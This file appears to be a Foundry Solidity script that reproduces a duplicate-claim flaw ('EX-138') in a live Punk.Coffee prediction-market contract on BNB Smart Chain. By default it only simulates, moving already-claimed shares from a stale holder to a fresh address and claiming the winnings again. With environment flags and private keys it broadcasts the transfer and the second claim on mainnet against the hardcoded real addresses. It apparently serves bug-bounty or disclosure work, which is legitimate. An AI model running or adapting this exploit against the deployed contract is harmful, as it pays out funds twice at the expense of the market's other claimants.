// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20P { function balanceOf(address) external view returns (uint256); }
interface IPunkMarket {
    function safeTransferFrom(address from, address to, uint256 id, uint256 amount, bytes calldata data) external;
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function claimWinnings() external returns (uint256);
    function hasUserClaimed(address) external view returns (bool);
    function getClaimableWinnings(address) external view returns (uint256);
    function getMarketInfo() external view returns (string memory,uint256,string memory,uint256,uint256,bool,bool,uint8,string[] memory,bool);
}
interface IBeaconP { function implementation() external view returns (address); }

/// @notice EX-138 Punk.Coffee stale-share duplicate claim — cooperative reproduction.
/// @dev NO-GO package: requires the stale pre-upgrade holder 0x8eA7... to sign a
///      transfer or claim. An unprivileged attacker cannot execute this.
///      Default is dry-run simulation (pranks the stale holder locally, no key).
///      Broadcast requires CONFIRM_BROADCAST=YES and PRIVATE_KEY (fresh holder) or
///      STALE_HOLDER_PRIVATE_KEY (only if the stale holder themselves cooperates).
contract ClaimFresh is Script {
    IPunkMarket constant M = IPunkMarket(0xbF47883c111f42E5709651aFA1c027503Ec0B237);
    IERC20P constant USDT = IERC20P(0x55d398326f99059fF775485246999027B3197955);
    IBeaconP constant BEACON = IBeaconP(0x0d5D1685c82E933fF0cB50454B2E10b32e40a157);
    address constant STALE = 0x8eA73656A890F600d1116028B29CfA9ba2AC169f;
    address constant EXPECTED_IMPL = 0x5164352870eAb3076e92afCcce7F3526a2a14A5e;

    function run() external {
        require(block.chainid == 56, "wrong chain (expect BSC 56)");
        require(BEACON.implementation() == EXPECTED_IMPL, "implementation changed");
        (, , , , , bool resolved, bool aborted, uint8 win, , ) = M.getMarketInfo();
        require(resolved && !aborted && win == 1, "market state changed");
        require(M.hasUserClaimed(STALE), "stale holder not legacy-claimed");
        require(M.balanceOf(STALE, 1) == 5e18, "stale shares changed");

        bool confirm = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("NO")))) == keccak256(bytes("YES"));
        if (confirm) {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY env required");
            address fresh = vm.addr(pk);
            require(M.balanceOf(fresh, 1) > 0, "fresh signer has no stale shares; holder must transfer first");
            require(!M.hasUserClaimed(fresh), "fresh signer already claimed");
            vm.startBroadcast(pk);
            uint256 paid = M.claimWinnings();
            vm.stopBroadcast();
            console2.log("broadcast_claim_usdt_wei", paid);
        } else {
            address fresh = vm.envOr("FRESH_ADDRESS", address(0xF4E5));
            uint256 before = USDT.balanceOf(address(M));
            vm.prank(STALE);
            M.safeTransferFrom(STALE, fresh, 1, 5e18, "");
            require(M.balanceOf(fresh, 1) == 5e18, "transfer sim failed");
            uint256 claimable = M.getClaimableWinnings(fresh);
            vm.prank(fresh);
            uint256 paid = M.claimWinnings();
            require(paid == 5575880281690140845, "unexpected payout");
            require(M.balanceOf(fresh, 1) == 0, "shares not burned");
            console2.log("dry_run_market_usdt_before", before);
            console2.log("dry_run_claimable_usdt_wei", claimable);
            console2.log("dry_run_paid_usdt_wei", paid);
            console2.log("dry_run_market_usdt_after", USDT.balanceOf(address(M)));
            console2.log("dry_run_note_no_holder_key_available", uint256(1));
        }
    }
}

/// @notice Step 1 script: only the stale holder (or their authorised signer) can move shares.
contract TransferStale is Script {
    IPunkMarket constant M = IPunkMarket(0xbF47883c111f42E5709651aFA1c027503Ec0B237);
    address constant STALE = 0x8eA73656A890F600d1116028B29CfA9ba2AC169f;
    function run() external {
        require(block.chainid == 56, "wrong chain");
        address recipient = vm.envAddress("RECIPIENT");
        require(M.balanceOf(STALE, 1) == 5e18, "stale shares changed");
        bool confirm = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("NO")))) == keccak256(bytes("YES"));
        if (confirm) {
            uint256 pk = vm.envUint("STALE_HOLDER_PRIVATE_KEY");
            require(vm.addr(pk) == STALE, "key is not stale holder");
            vm.startBroadcast(pk);
            M.safeTransferFrom(STALE, recipient, 1, 5e18, "");
            vm.stopBroadcast();
        } else {
            vm.prank(STALE);
            M.safeTransferFrom(STALE, recipient, 1, 5e18, "");
            console2.log("dry_run_transfer_recipient_shares", M.balanceOf(recipient, 1));
        }
    }
}
